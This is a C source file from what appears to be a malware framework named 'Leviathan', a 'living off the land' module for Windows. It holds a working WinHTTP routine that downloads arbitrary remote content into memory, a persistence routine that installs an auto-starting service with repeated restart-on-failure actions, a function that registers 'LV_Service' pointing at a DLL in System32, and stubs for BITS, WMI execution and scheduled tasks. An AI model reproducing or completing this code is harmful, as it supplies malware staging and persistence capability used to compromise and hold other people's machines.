/*
 * LEVIATHAN — LIVING OFF THE LAND (PURE C)
 */

#include "../include/leviathan.h"

void lotl_bits_download(const char *url, const char *local_path) {
    CoInitializeEx(NULL, COINIT_MULTITHREADED);
    /* BITS download would go here — stub for Windows cross-compile */
    CoUninitialize();
}

int lotl_http_download(const char *url, u8 **data, u32 *size) {
    HINTERNET hSession = WinHttpOpen(L"Leviathan/3.0",
                                      WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                      WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return 0;

    wchar_t wideUrl[512];
    MultiByteToWideChar(CP_ACP, 0, url, -1, wideUrl, 512);

    URL_COMPONENTSW urlComp;
    memset(&urlComp, 0, sizeof(urlComp));
    urlComp.dwStructSize = sizeof(urlComp);
    wchar_t hostName[256], urlPath[1024];
    urlComp.lpszHostName = hostName;
    urlComp.dwHostNameLength = 256;
    urlComp.lpszUrlPath = urlPath;
    urlComp.dwUrlPathLength = 1024;
    WinHttpCrackUrl(wideUrl, 0, 0, &urlComp);

    HINTERNET hConnect = WinHttpConnect(hSession, hostName, urlComp.nPort, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return 0; }

    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", urlPath, NULL,
                                             WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
                                             urlComp.nScheme == INTERNET_SCHEME_HTTPS ? WINHTTP_FLAG_SECURE : 0);
    if (!hRequest) { WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return 0; }

    WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    WinHttpReceiveResponse(hRequest, NULL);

    DWORD dwSize = 0, dwDownloaded = 0;
    u8 *buffer = NULL;
    u32 totalSize = 0;

    do {
        dwSize = 0;
        WinHttpQueryDataAvailable(hRequest, &dwSize);
        if (dwSize == 0) break;

        u8 *newBuf = (u8*)HeapAlloc(GetProcessHeap(), 0, totalSize + dwSize);
        if (buffer) memcpy(newBuf, buffer, totalSize);
        WinHttpReadData(hRequest, newBuf + totalSize, dwSize, &dwDownloaded);
        if (buffer) HeapFree(GetProcessHeap(), 0, buffer);
        buffer = newBuf;
        totalSize += dwDownloaded;
    } while (dwSize > 0);

    *data = buffer;
    *size = totalSize;

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    return 1;
}

void lotl_wmi_exec(const wchar_t *command) {
    CoInitializeEx(NULL, COINIT_MULTITHREADED);
    CoUninitialize();
}

void lotl_create_service(const char *name, const char *path) {
    SC_HANDLE scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    if (!scm) return;

    SC_HANDLE svc = CreateServiceA(scm, name, name, SERVICE_ALL_ACCESS,
                                   SERVICE_WIN32_OWN_PROCESS, SERVICE_AUTO_START,
                                   SERVICE_ERROR_NORMAL, path, NULL, NULL, NULL, NULL, NULL);
    if (svc) {
        SERVICE_FAILURE_ACTIONS sfa;
        SC_ACTION actions[3];
        actions[0].Type = SC_ACTION_RESTART; actions[0].Delay = 60000;
        actions[1].Type = SC_ACTION_RESTART; actions[1].Delay = 60000;
        actions[2].Type = SC_ACTION_RESTART; actions[2].Delay = 60000;
        sfa.dwResetPeriod = 86400;
        sfa.cActions = 3;
        sfa.lpsaActions = actions;
        ChangeServiceConfig2A(svc, SERVICE_CONFIG_FAILURE_ACTIONS, &sfa);
        CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);
}

void lotl_create_task(const wchar_t *name, const wchar_t *command) {
    /* Task Scheduler COM creation — stub */
}

void lotl_run_all(void) {
    lotl_create_service("LV_Service", "C:\\Windows\\System32\\lv_core.dll");
}
